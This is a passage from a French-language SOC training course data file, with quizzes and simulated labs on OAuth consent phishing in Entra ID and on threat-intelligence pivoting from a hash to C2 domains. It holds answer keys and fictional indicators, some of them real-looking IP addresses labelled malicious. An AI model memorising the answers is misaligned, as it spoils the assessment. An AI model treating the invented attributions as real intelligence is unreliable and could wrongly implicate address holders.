      },
      {
        id: 'm10-q4',
        prompt: 'Lors de la remédiation d’un Illicit Consent Grant, quelle action est obligatoire en plus de la révocation des sessions utilisateur ?',
        options: [
          'Révoquer et supprimer l’Enterprise Application / Service Principal malveillant dans Entra ID',
          'Changer le fond d’écran du poste',
          'Redémarrer le routeur Wi-Fi',
          'Fermer le ticket sans action'
        ],
        correctIndex: 0,
        explanation:
          'Il faut révoquer les permissions OAuth et supprimer/désactiver le Service Principal de l’application malveillante.'
      }
    ],
    lab: {
      type: 'siem',
      consoleName: 'Microsoft Sentinel — Tables: SigninLogs & AuditLogs (Entra ID)',
      alertTitle: 'Alerte Sentinel #MS-774 : Consentement OAuth suspect à hauts privilèges Graph',
      scenarioBrief:
        'Microsoft Sentinel lève une alerte sur un consentement d’application non vérifiée dans votre tenant Entra ID. Inspectez les journaux SigninLogs et AuditLogs pour identifier la victime, le nom exact de l’application malveillante, la permission critique accordée et qualifier l’incident.',
      objectives: [
        'Filtrer les journaux Entra ID (AuditLogs / SigninLogs)',
        'Identifier l’application malveillante non vérifiée et la permission Microsoft Graph accordée',
        'Valider la qualification Vrai Positif et le rapport d’escalade Sentinel'
      ],
      logs: [
        {
          id: 'ent-1',
          timestamp: '2026-12-03 10:02:14 UTC',
          severity: 'INFO',
          host: 'EntraID-Tenant',
          eventId: 'SigninLogs',
          user: 'c.lefevre@entreprise-corp.fr',
          srcIp: '82.64.18.102',
          action: 'SIGNIN_SUCCESS',
          details: 'App: Microsoft Teams | ConditionalAccess: Success | Paris, FR',
          raw: '{"table":"SigninLogs","user":"c.lefevre@entreprise-corp.fr","app":"Microsoft Teams","ca":"success","ip":"82.64.18.102"}'
        },
        {
          id: 'ent-2',
          timestamp: '2026-12-03 10:15:40 UTC',
          severity: 'MEDIUM',
          host: 'EntraID-Tenant',
          eventId: 'SigninLogs',
          user: 'd.fabre@entreprise-corp.fr',
          srcIp: '193.142.146.35',
          action: 'SIGNIN_MFA_PROMPT',
          details: 'App: DocuSign-FastVerify | RiskLevel: High | Anonymous Proxy IP',
          raw: '{"table":"SigninLogs","user":"d.fabre@entreprise-corp.fr","app":"DocuSign-FastVerify","risk":"high","src_ip":"193.142.146.35"}',
          isMalicious: true
        },
        {
          id: 'ent-3',
          timestamp: '2026-12-03 10:16:08 UTC',
          severity: 'CRITICAL',
          host: 'EntraID-Tenant',
          eventId: 'AuditLogs',
          user: 'd.fabre@entreprise-corp.fr',
          srcIp: '193.142.146.35',
          action: 'Consent to application',
          details: 'AppDisplayName: DocuSign-FastVerify (Unverified) | Scope: Mail.ReadWrite.All, offline_access',
          raw: '{"table":"AuditLogs","operation":"Consent to application","initiatedBy":"d.fabre@entreprise-corp.fr","app":"DocuSign-FastVerify","verifiedPublisher":false,"scopes":["Mail.ReadWrite.All","offline_access"]}',
          isMalicious: true
        },
        {
          id: 'ent-4',
          timestamp: '2026-12-03 10:17:22 UTC',
          severity: 'HIGH',
          host: 'EntraID-Tenant',
          eventId: 'GraphAPI',
          user: 'd.fabre@entreprise-corp.fr',
          srcIp: '193.142.146.35',
          action: 'MAILBOX_ITEMS_ACCESSED',
          details: 'AppId: DocuSign-FastVerify accessed 312 messages via /v1.0/me/messages in 18 seconds',
          raw: '{"table":"CloudAppEvents","app":"DocuSign-FastVerify","user":"d.fabre@entreprise-corp.fr","endpoint":"/v1.0/me/messages","count":312}',
          isMalicious: true
        }
      ],
      verdictOptions: [
        { id: 'tp', label: 'Vrai Positif — Révoquer l’application Entra ID, couper les sessions et activer Admin Consent', isCorrect: true },
        { id: 'bp', label: 'Bénin Positif — Intégration officielle DocuSign validée', isCorrect: false },
        { id: 'fp', label: 'Faux Positif — Activité Teams normale', isCorrect: false }
      ],
      questions: [
        {
          id: 'entra_victim',
          label: 'Adresse email complète de l’utilisateur victime du Consent Phishing',
          placeholder: 'Ex: u.nom@entreprise-corp.fr',
          acceptedAnswers: ['d.fabre@entreprise-corp.fr'],
          hint: 'Consultez l’événement AuditLogs "Consent to application".'
        },
        {
          id: 'rogue_app',
          label: 'Nom exact de l’application OAuth non vérifiée approuvée',
          placeholder: 'Ex: EvilApp',
          acceptedAnswers: ['docusign-fastverify'],
          hint: 'Regardez le champ AppDisplayName dans AuditLogs.'
        },
        {
          id: 'graph_scope',
          label: 'Permission Microsoft Graph critique sur la messagerie accordée',
          placeholder: 'Ex: Mail.Read',
          acceptedAnswers: ['mail.readwrite.all'],
          hint: 'Inspectez le tableau scopes dans le JSON brut de AuditLogs.'
        }
      ]
    }
  },
  {
    id: 'mod-11-threat-intel',
    number: 11,
    phase: 'Analyste SOC L2',
    title: 'Threat Intelligence, Pivot d’IOC & Cartographie d’Infrastructure',
    subtitle: 'Partir d’un seul hash suspect pour démanteler toute l’infrastructure C2 d’une campagne.',
    durationMinutes: 30,
    skills: ['VirusTotal', 'AbuseIPDB', 'WHOIS / Passive DNS', 'Pivot d’IOC'],
    mentorIntro:
      'Dernière épreuve d’expertise SOC L2. Un analyste L1 bloque l’IP qu’il voit dans son alerte. Un analyste L2 pivote via Threat Intelligence (VirusTotal, Passive DNS, WHOIS, AbuseIPDB) pour découvrir les domaines frères et bloquer TOUTE l’infrastructure attaquante avant la deuxième vague.',
    mentorPassDebrief:
      'Bravo ! Vous avez bouclé les 11 modules complets du cursus Bastion SOC (Fondations -> SOC L1 -> SOC L2 Avancé). Utilisez maintenant l’onglet Terrain SOC et les Examens Blancs pour affûter vos réflexes avant vos recrutements et certifications.',
    passScorePercent: 75,
    sections: [
      {
        id: 'm11-s1',
        title: '1. La Pyramide de la Douleur (Pyramid of Pain) & le Pivot d’IOC',
        summary:
          'Bloquer un hash SHA-256 ou une IP seule ne coûte que 2 minutes à un attaquant. En pivotant vers ses domaines, son ASN, ses certificats et surtout ses TTP, vous lui imposez un coût opérationnel majeur.',
        keyPoints: [
          'Pivot Hash -> C2 : VirusTotal révèle les adresses IP et domaines contactés par un binaire en sandbox.',
          'Pivot IP -> Domaines (Passive DNS) : une même IP C2 héberge souvent plusieurs domaines de phishing ou de staging de la même campagne.',
          'Pivot WHOIS / ASN : un registrar bulletproof ou une date de création de domaine inférieure à 7 jours (Newly Registered Domain) confirme une infrastructure jetable.'
        ],
        mentorWarning:
          'Ne téléchargez jamais un document interne confidentiel sur VirusTotal public ! En SOC, on recherche uniquement le HASH SHA-256 (jamais le fichier brut).'
      }
    ],
    theoryQuiz: [
      {
        id: 'm11-q1',
        prompt: 'Dans la "Pyramid of Pain" de David Bianco, quel indicateur est le plus difficile et coûteux à changer pour un attaquant ?',
        options: ['Les hashes de fichiers', 'Les adresses IP', 'Les TTP (Tactiques, Techniques et Procédures)', 'Les noms de domaines'],
        correctIndex: 2,
        explanation:
          'Les TTP sont au sommet de la pyramide : changer d’outils et de comportements oblige l’attaquant à repenser toute son opération.'
      },
      {
        id: 'm11-q2',
        prompt: 'Quelle précaution de confidentialité est OBLIGATOIRE avant d’interroger VirusTotal sur un fichier suspect interne ?',
        options: [
          'Envoyer directement le fichier PDF confidentiel pour analyse publique',
          'Rechercher uniquement son hash SHA-256 afin de ne jamais fuiter de document interne sur un service public',
          'Renommer le fichier en test.txt',
          'Désactiver HTTPS'
        ],
        correctIndex: 1,
        explanation:
          'Tout fichier téléversé sur VirusTotal public devient téléchargeable par les abonnés payants du monde entier. Toujours chercher le hash seul.'
      },
      {
        id: 'm11-q3',
        prompt: 'À quoi sert le Passive DNS lors d’un pivot Threat Intelligence sur une IP C2 ?',
        options: [
          'Chiffrer les disques du serveur',
          'Découvrir tous les autres noms de domaines malveillants ayant résolu vers cette même IP C2',
          'Réinitialiser le mot de passe Active Directory',
          'Tester la bande passante Internet'
        ],
        correctIndex: 1,
        explanation:
          'Le Passive DNS relie une IP C2 aux domaines frères utilisés dans la même campagne pour un blocage proactif.'
      },
      {
        id: 'm11-q4',
        prompt: 'Pourquoi un domaine créé il y a 2 jours (NRD — Newly Registered Domain) dans un email bancaire est-il hautement suspect ?',
        options: [
          'Les banques changent de nom de domaine chaque semaine',
          'Les attaquants enregistrent des domaines jetables juste avant leurs campagnes de phishing/C2 pour éviter les listes noires',
          'Les domaines récents ne supportent pas TCP',
          'Ce n’est jamais un indicateur de risque'
        ],
        correctIndex: 1,
        explanation:
          'Les domaines nouvellement enregistrés (< 30 jours) sont massivement associés aux campagnes de phishing et infrastructures C2 jetables.'
      }
    ],
    lab: {
      type: 'threat_intel',
      caseId: 'TI-2026-PIVOT-04',
      initialIndicator: '7c4a8d09ca3762af61e59520943dc26494f8941b',
      scenarioBrief:
        'L’EDR a bloqué un binaire inconnu (hash 7c4a8d09ca3762af61e59520943dc26494f8941b). Utilisez la console Threat Intelligence pour pivoter du hash -> IP C2 -> domaines frères (Passive DNS) -> attribution du groupe de menace, puis complétez votre fiche de blocage proactif.',
      objectives: [
        'Rechercher le hash initial dans la console Threat Intelligence',
        'Cliquer sur les pivots (IP C2 puis domaine secondaire) pour cartographier toute la campagne',
        'Identifier l’IP C2, le domaine frère caché et le groupe de menace attribué'
      ],
      artifacts: {
        '7c4a8d09ca3762af61e59520943dc26494f8941b': {
          indicator: '7c4a8d09ca3762af61e59520943dc26494f8941b',
          kind: 'hash',
          verdict: 'MALVEILLANT',
          sourceSummary: 'VirusTotal : 54 / 72 détections (Backdoor.Win64.ShadowLoader)',
          details: [
            { label: 'Type de fichier', value: 'Win64 PE Executable (DLL)' },
            { label: 'Première soumission', value: '2026-12-01 08:12 UTC' },
            { label: 'IP C2 contactée (Sandbox)', value: '194.87.211.94' },
            { label: 'Famille / Cluster', value: 'ShadowLoader (Campagne FIN-EU-Q4)' }
          ],
          pivots: ['194.87.211.94']
        },
        '194.87.211.94': {
          indicator: '194.87.211.94',
          kind: 'ip',
          verdict: 'MALVEILLANT',
          sourceSummary: 'AbuseIPDB : Score de confiance 100% (418 signalements C2 / Brute Force)',
          details: [
            { label: 'ASN / Hébergeur', value: 'AS208091 — Bulletproof VPS Hosting Ltd' },
            { label: 'Pays', value: 'Moldavie (MD)' },
            { label: 'Passive DNS (Domaine 1)', value: 'cdn-update-eu.net' },
            { label: 'Passive DNS (Domaine frère 2)', value: 'swift-portal-verify.org' }
          ],
          pivots: ['cdn-update-eu.net', 'swift-portal-verify.org']
        },
        'cdn-update-eu.net': {
          indicator: 'cdn-update-eu.net',
          kind: 'domain',
          verdict: 'MALVEILLANT',
          sourceSummary: 'WHOIS / Threat Feed : Domaine C2 actif enregistré il y a 4 jours',
          details: [
            { label: 'Date création WHOIS', value: '2026-11-29 (NRD — 4 jours)' },
            { label: 'Certificat TLS', value: 'Let’s Encrypt (émetteur automatisé)' },
            { label: 'Usage observé', value: 'Livraison stage 2 ShadowLoader' }
          ],
          pivots: ['swift-portal-verify.org']
        },
        'swift-portal-verify.org': {
          indicator: 'swift-portal-verify.org',
          kind: 'domain',
          verdict: 'MALVEILLANT',
          sourceSummary: 'Threat Intel Attribution : Portail phishing bancaire lié à FIN-COBALT',
          details: [
            { label: 'Date création WHOIS', value: '2026-11-30 (NRD — 3 jours)' },
            { label: 'IP résolue', value: '194.87.211.94' },
            { label: 'Groupe de menace attribué', value: 'FIN-COBALT (UNC-4910)' },
            { label: 'Recommandation SOC', value: 'Bloquer immédiatement sur DNS/Proxy avant la phase phishing' }
          ],
          pivots: ['194.87.211.94']
        }
      },
      questions: [
        {
          id: 'ti_ip',
          label: 'Adresse IP du serveur C2 révélée par le pivot du hash',
          placeholder: 'Ex: 198.51.100.1',
          acceptedAnswers: ['194.87.211.94'],
          hint: 'Lancez la recherche sur le hash initial et regardez IP C2 contactée.'
        },
        {
          id: 'ti_sibling',
          label: 'Domaine frère de phishing bancaire découvert via Passive DNS',
          placeholder: 'Ex: exemple-phish.org',
          acceptedAnswers: ['swift-portal-verify.org', 'swift-portal-verify[.]org'],
          hint: 'Pivotez sur l’IP 194.87.211.94 pour afficher les domaines Passive DNS.'
        },
        {
          id: 'ti_group',
          label: 'Nom du groupe de menace attribué sur le domaine frère',
          placeholder: 'Ex: APT29',
          acceptedAnswers: ['fin-cobalt', 'unc-4910', 'fin-cobalt (unc-4910)'],
          hint: 'Cliquez sur le pivot swift-portal-verify.org pour lire l’attribution.'
        }
      ]
    }
  }
];
